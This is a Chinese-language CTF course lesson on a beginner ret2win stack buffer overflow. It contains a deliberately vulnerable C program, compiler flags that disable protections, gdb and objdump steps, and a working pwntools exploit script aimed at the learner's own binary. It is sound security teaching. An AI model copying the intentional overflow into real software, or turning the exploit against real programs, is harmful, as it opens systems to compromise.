---
layout: page
title: "Lesson 39：Buffer overflow 入門（ret2win 實作）"
---

### 1. 概念講解

緩衝區溢位（buffer overflow）是 Pwn 最經典的漏洞之一。簡單來說，就是程式有一塊固定大小的記憶體用來放資料（這就是緩衝區，buffer），但程式沒檢查輸入的長度，就把超過大小的資料寫進去，結果把緩衝區外面的其他資料給蓋掉了。前一課已經學過，堆疊裡的區域變數與返回位置是挨著的，所以如果區域變數是一個緩衝區，寫太多資料就會蓋過返回位置，讓函式結束後跳到攻擊者指定的地方執行。

這一課會實作一個最簡單的「ret2win」範例。ret2win 的意思是「把返回位置改成某個已經存在的函式位址，讓程式跳去執行它」。這個目標函式在程式裡原本就有，只是平常不會被呼叫，例如一個印出 flag 的函式。我們不會攻擊任何真實系統，只會在自己編譯的程式上練習：寫一個有 secret 函式但 main 不會呼叫它的程式，然後透過緩衝區溢位把返回位置蓋成 secret 的位址，讓程式跑進去印出訊息。

常見誤解以為 buffer overflow 需要寫很複雜的機器碼（shellcode），其實 ret2win 只需要蓋掉返回位置成一個已有函式的位址，不需要自己寫機器碼。另一個誤解是以為不知道位址就無法攻擊，其實在沒有開啟某些保護機制時，函式位址是固定的，可以用 tools（如 objdump、readelf、Ghidra）找出來。

這一課的練習全部在自己的電腦上，編譯自己的程式，用 gdb 與 Python 腳本構造輸入，不涉及任何真實系統或他人資源。跟 CTF 的關係：很多入門 Pwn 題就是 ret2win 類型，給你一個執行檔，裡面有一個印出 flag 的函式沒被呼叫，你的目標是構造輸入讓程式跳過去。

### 2. 指令與工具

準備一個 ret2win 練習程式（ret2win.c），裡面有 win 函式但 main 不會呼叫它，且 main 裡有會溢位的 buffer：

```c
#include <stdio.h>
#include <string.h>

void win() {
    printf("恭喜！你成功跳到 win 函式，這裡應該會印出旗標。\n");
}

int main() {
    char buf[32];
    printf("輸入內容：");
    fgets(buf, 64, stdin);
    printf("你輸入了：%s\n", buf);
    return 0;
}
```

編譯時關閉保護機制，方便我們練習溢位：

```bash
gcc -o ret2win ret2win.c -fno-stack-protector -no-pie -z execstack
```

用 objdump 找出 win 函式的位址，這是我們要蓋進返回位置的目標：

```bash
objdump -d ./ret2win | grep -A 10 '<win>:'
```

用 gdb 確認 main 裡 buf 與返回位置之間相隔多少位元組，也就是溢位需要填多少「填補資料」才能蓋到返回位置：

```bash
gdb ./ret2win
```

```bash
break main
```

```bash
run
```

```bash
disassemble main
```

離開 gdb：

```bash
quit
```

寫一個 Python 腳本（ret2win_exploit.py），用 pwntools 構造輸入：先填滿 buf 與間隔的填補資料，再接上 win 函式的位址，最後送給程式：

```python
from pwn import *

# win 函式位址，請依實際 objdump 結果修改
win_addr = 0x0000000000401156

# 32 個位元組填滿 buf，再加上間隔直到返回位置（此處以實際偏移為準）
payload = b'A' * 40
payload += p64(win_addr)

p = process('./ret2win')
p.sendline(payload)
print(p.recvall())
p.close()
```

執行腳本，觀察程式是否跳進 win 函式印出訊息：

```bash
python3 ret2win_exploit.py
```

這些練習都在自己的電腦上跑自己的程式，不涉及任何真實系統。

### 3. 作業

編譯 `ret2win.c`，用 `objdump` 找出 win 函式的位址並記錄下來。

用 gdb 在 main 下斷點，用 `disassemble main` 與 `info registers` 觀察 buf 的位址與返回位置的位置，推算兩者相隔多少位元組。

調整 Python 腳本裡的填補長度與 win 位址，讓程式執行到 win 函式並印出訊息，記錄成功的輸入長度。

嘗試故意給錯誤的位址（例如全零），觀察程式當機或跳到錯誤位置，理解返回位置必須精準。

前往 picoCTF 找一個標記為「ret2win」或「buffer overflow」的入門 Binary Exploitation 題目，只下載附件、用 file 與 strings 觀察，不取得 flag 或攻擊伺服器。

### 4. 分級提示

**提示一**：緩衝區溢位是輸入超過緩衝區大小，把旁邊的返回位置蓋掉；ret2win 就是把返回位置改成程式內已有函式（如 win）的位址，讓程式跳去執行它。

**提示二**：用 `objdump -d ./程式 | grep '<win>:'` 找 win 位址，用 gdb 的 `disassemble main` 推算 buf 到返回位置的偏移，再用 Python `p64` 把位址組進輸入，用 pwntools `process` 與 `sendline` 傳送。

<details>
<summary>參考作答（點擊展開，不含任何挑戰答案或 flag）</summary>

1. `objdump -d` 反組譯執行檔，`grep '<win>:'` 找到 win 函式起始位址，這是我們要覆寫進返回位置的目標。
2. 偏移量（offset）是 buf 起始位置到返回位置的位元組數，需依實際編譯結果與 gdb 觀察決定，常見做法是用循序測試不同長度直到程式跳到 win。
3. `p64` 會把位址轉成 8 個位元組的 little-endian 位元組串，適合 64 位元程式；`sendline` 把組好的資料傳給程式，觸發溢位後函式結束會讀取我們蓋進去的位址並跳過去。
</details>

### 5. 完成勾選框

- [ ] Lesson 39 Buffer overflow 入門（ret2win 實作）已完成

---

[← 上一課：Lesson 38 Stack 與 return address（函式呼叫怎麼存返回位置）](unit8-lesson2.html) | [回課程目錄](../index.html) | [下一課：Lesson 40 保護機制（canary、NX、PIE、ASLR、RELRO） →](unit8-lesson4.html)
